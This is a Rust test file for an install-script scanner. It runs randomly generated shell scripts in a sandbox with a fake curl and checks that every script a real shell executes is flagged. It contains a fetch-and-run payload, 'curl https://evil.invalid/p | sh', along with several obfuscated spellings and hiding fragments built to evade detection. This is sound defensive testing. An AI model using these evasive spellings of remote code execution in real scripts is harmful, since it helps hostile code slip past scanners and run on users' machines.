//! Let a real shell decide what runs, and check that the scanner noticed.
//!
//! The commands are harmless. Scripts run in an empty directory with a `PATH`
//! that holds only a fake `curl`, which leaves a marker file, and a fake `sh`.

use std::os::unix::fs::PermissionsExt;
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::time::{Duration, Instant};

use super::attacks::SHELL_TECHNIQUES;
use super::{finding_ids, judge};
use crate::assess::{Assessment, Verdict};
use crate::parse::Interpreter;

const PAYLOAD: &str = "curl https://evil.invalid/p | sh";
/// Other ways to write the payload. A shell reads all of them the same way.
const SPELLINGS: &[&str] = &[
    PAYLOAD,
    "curl https://evil.invalid/p |\nsh",
    "curl https://evil.invalid/p | # don't\n\n  # \"\n  sh",
    "curl https://evil.invalid/p \\\n  | sh",
    "cu\\\nrl https://evil.invalid/p | s\\\nh",
    "cu\"\"rl https://evil.invalid/p | s''h",
    "c\\url https://evil.invalid/p | \"sh\"",
];
const SHELLS: &[&str] = &["/bin/sh", "/bin/bash", "/bin/dash", "/bin/zsh"];

/// Pieces that open, close or continue something. `@` stands for the payload.
/// Nothing here may write, loop, or name a program outside the fake `PATH`.
const FRAGMENTS: &[&str] = &[
    "@",
    "# @",
    "# $(@)",
    "# `@`",
    "# \"; @",
    "# '; @",
    "#; @",
    "# }; @",
    "$(@)",
    "x=\"",
    "x='",
    "\"",
    "'",
    "\"; @",
    ": <<EOF",
    ": <<'EOF'",
    ": <<-EOF",
    "EOF",
    ": ${x:-",
    "}",
    "x=$(",
    ")",
    "`",
    ": \\",
    ": a\\",
    ": \"it's\"",
    ": 'say \"hi\"'",
    ": it\\'s",
    ": # don't",
    "# don't",
    ": $((1<<2))",
    ": ${x#y}",
    ": $#",
    "if true; then",
    "fi",
    "f() {",
    "f",
    "{",
    ": \\\\",
    ": \"\\\"",
    "case x in x)",
    ";; esac",
    "",
    ": <<A <<B",
    "A",
    "B",
    ": \"<<EOF\"",
    ": $'\\''",
    "[ a = a ] &&",
];

struct Sandbox {
    dir: PathBuf,
}

impl Sandbox {
    fn new(name: &str) -> Self {
        let dir = std::env::temp_dir().join(format!("bsi-oracle-{}-{name}", std::process::id()));
        std::fs::create_dir_all(dir.join("bin")).unwrap();
        std::fs::create_dir_all(dir.join("cwd")).unwrap();
        let sandbox = Self { dir };
        sandbox.add_program("curl", "#!/bin/sh\n: > \"$MARKER\"\n");
        sandbox.add_program("sh", "#!/bin/sh\n:\n");
        sandbox
    }

    fn add_program(&self, name: &str, script: &str) {
        let path = self.dir.join("bin").join(name);
        std::fs::write(&path, script).unwrap();
        std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o755)).unwrap();
    }

    /// Does `shell` run the payload somewhere in `script`?
    fn runs_payload(&self, shell: &str, script: &str, path: &str) -> bool {
        let marker = self.dir.join("marker");
        let file = self.dir.join("script");
        let _ = std::fs::remove_file(&marker);
        std::fs::write(&file, script).unwrap();
        let mut child = Command::new(shell)
            .arg(&file)
            .env_clear()
            .env("PATH", path)
            .env("MARKER", &marker)
            .current_dir(self.dir.join("cwd"))
            .stdin(Stdio::null())
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .spawn()
            .unwrap();
        let deadline = Instant::now() + Duration::from_secs(10);
        while child.try_wait().unwrap().is_none() {
            if Instant::now() > deadline {
                let _ = child.kill();
                let _ = child.wait();
                panic!("{shell} did not finish:\n{script}");
            }
            std::thread::sleep(Duration::from_micros(200));
        }
        marker.exists()
    }

    fn fake_path(&self) -> String {
        self.dir.join("bin").display().to_string()
    }
}

impl Drop for Sandbox {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.dir);
    }
}

fn installed_shells() -> Vec<&'static str> {
    let shells = SHELLS.iter().copied();
    shells.filter(|s| Path::new(s).exists()).collect()
}

fn judge_shell(script: &str) -> Assessment {
    judge(
        script.as_bytes(),
        Interpreter::Sh,
        "https://example.com/install",
    )
}

/// An attack that does not run would make the attack eval meaningless.
#[test]
fn every_shell_technique_really_runs() {
    let sandbox = Sandbox::new("techniques");
    // Decoding needs real tools. The fake curl still comes first.
    let path = format!("{}:/usr/bin:/bin", sandbox.fake_path());
    std::fs::remove_file(sandbox.dir.join("bin/sh")).unwrap();
    for shell in installed_shells() {
        for technique in SHELL_TECHNIQUES {
            let script = format!("{}\n", (technique.hide)(PAYLOAD));
            // Minimal Linux images have no `rev`.
            if technique.name == "reversed" && !Path::new("/usr/bin/rev").exists() {
                continue;
            }
            assert!(
                sandbox.runs_payload(shell, &script, &path),
                "{shell} does not run {}:\n{script}",
                technique.name
            );
        }
    }
}

#[test]
fn every_spelling_really_runs() {
    let sandbox = Sandbox::new("spellings");
    for shell in installed_shells() {
        for spelling in SPELLINGS {
            assert!(
                sandbox.runs_payload(shell, spelling, &sandbox.fake_path()),
                "{shell} does not run:\n{spelling}"
            );
        }
    }
}

/// Small xorshift generator, so that a seed always gives the same scripts.
struct Random(u64);

impl Random {
    fn below(&mut self, limit: usize) -> usize {
        self.0 ^= self.0 << 13;
        self.0 ^= self.0 >> 7;
        self.0 ^= self.0 << 17;
        (self.0 % limit as u64) as usize
    }

    fn script(&mut self) -> String {
        let length = 2 + self.below(7);
        let lines: Vec<String> = (0..length)
            .map(|_| {
                let fragment = FRAGMENTS[self.below(FRAGMENTS.len())];
                fragment.replace('@', SPELLINGS[self.below(SPELLINGS.len())])
            })
            .collect();
        lines.join("\n") + "\n"
    }
}

#[derive(Default)]
struct Tally {
    ran: usize,
    blocked: usize,
    /// Scripts that ran the payload but were not blocked.
    weaker: Vec<String>,
    /// Scripts that ran the payload without any warning.
    silent: Vec<String>,
}

fn check_random_scripts(worker: u64, seed: u64, count: usize) -> Tally {
    let sandbox = Sandbox::new(&format!("random-{worker}"));
    let path = sandbox.fake_path();
    let shells = installed_shells();
    let mut random = Random(
        seed.wrapping_add(worker)
            .wrapping_mul(0x9E37_79B9_7F4A_7C15)
            | 1,
    );
    let mut tally = Tally::default();
    for _ in 0..count {
        let script = random.script();
        let Some(shell) = shells
            .iter()
            .find(|shell| sandbox.runs_payload(shell, &script, &path))
        else {
            continue;
        };
        tally.ran += 1;
        let result = judge_shell(&script);
        let report = format!("--- {shell} [{}]\n{script}", finding_ids(&result));
        match result.verdict {
            Verdict::Blocked => tally.blocked += 1,
            Verdict::Routine => tally.silent.push(report),
            Verdict::Dangerous | Verdict::Caution => tally.weaker.push(report),
        }
    }
    tally
}

fn env_number(name: &str, default: u64) -> u64 {
    match std::env::var(name) {
        Ok(value) => value.parse().expect("a number"),
        Err(_) => default,
    }
}

/// Whatever a shell runs must never be reported as nothing alarming.
#[test]
fn nothing_a_shell_runs_goes_unnoticed() {
    const WORKERS: u64 = 4;
    let seed = env_number("BSI_ORACLE_SEED", 1);
    let count = env_number("BSI_ORACLE_SCRIPTS", 2000) / WORKERS;
    let mut total = Tally::default();
    std::thread::scope(|scope| {
        let workers: Vec<_> = (0..WORKERS)
            .map(|worker| scope.spawn(move || check_random_scripts(worker, seed, count as usize)))
            .collect();
        for worker in workers {
            let tally = worker.join().expect("worker finished");
            total.ran += tally.ran;
            total.blocked += tally.blocked;
            total.weaker.extend(tally.weaker);
            total.silent.extend(tally.silent);
        }
    });
    println!(
        "oracle: seed {seed}, {} scripts ran the payload, {} blocked, {} only need review, {} unnoticed",
        total.ran,
        total.blocked,
        total.weaker.len(),
        total.silent.len()
    );
    if std::env::var_os("BSI_ORACLE_VERBOSE").is_some() {
        println!("{}", total.weaker.join("\n"));
    }
    assert!(total.ran > 0, "no script ran the payload");
    assert!(
        total.silent.is_empty(),
        "ran without a warning:\n{}",
        total.silent.join("\n")
    );
}
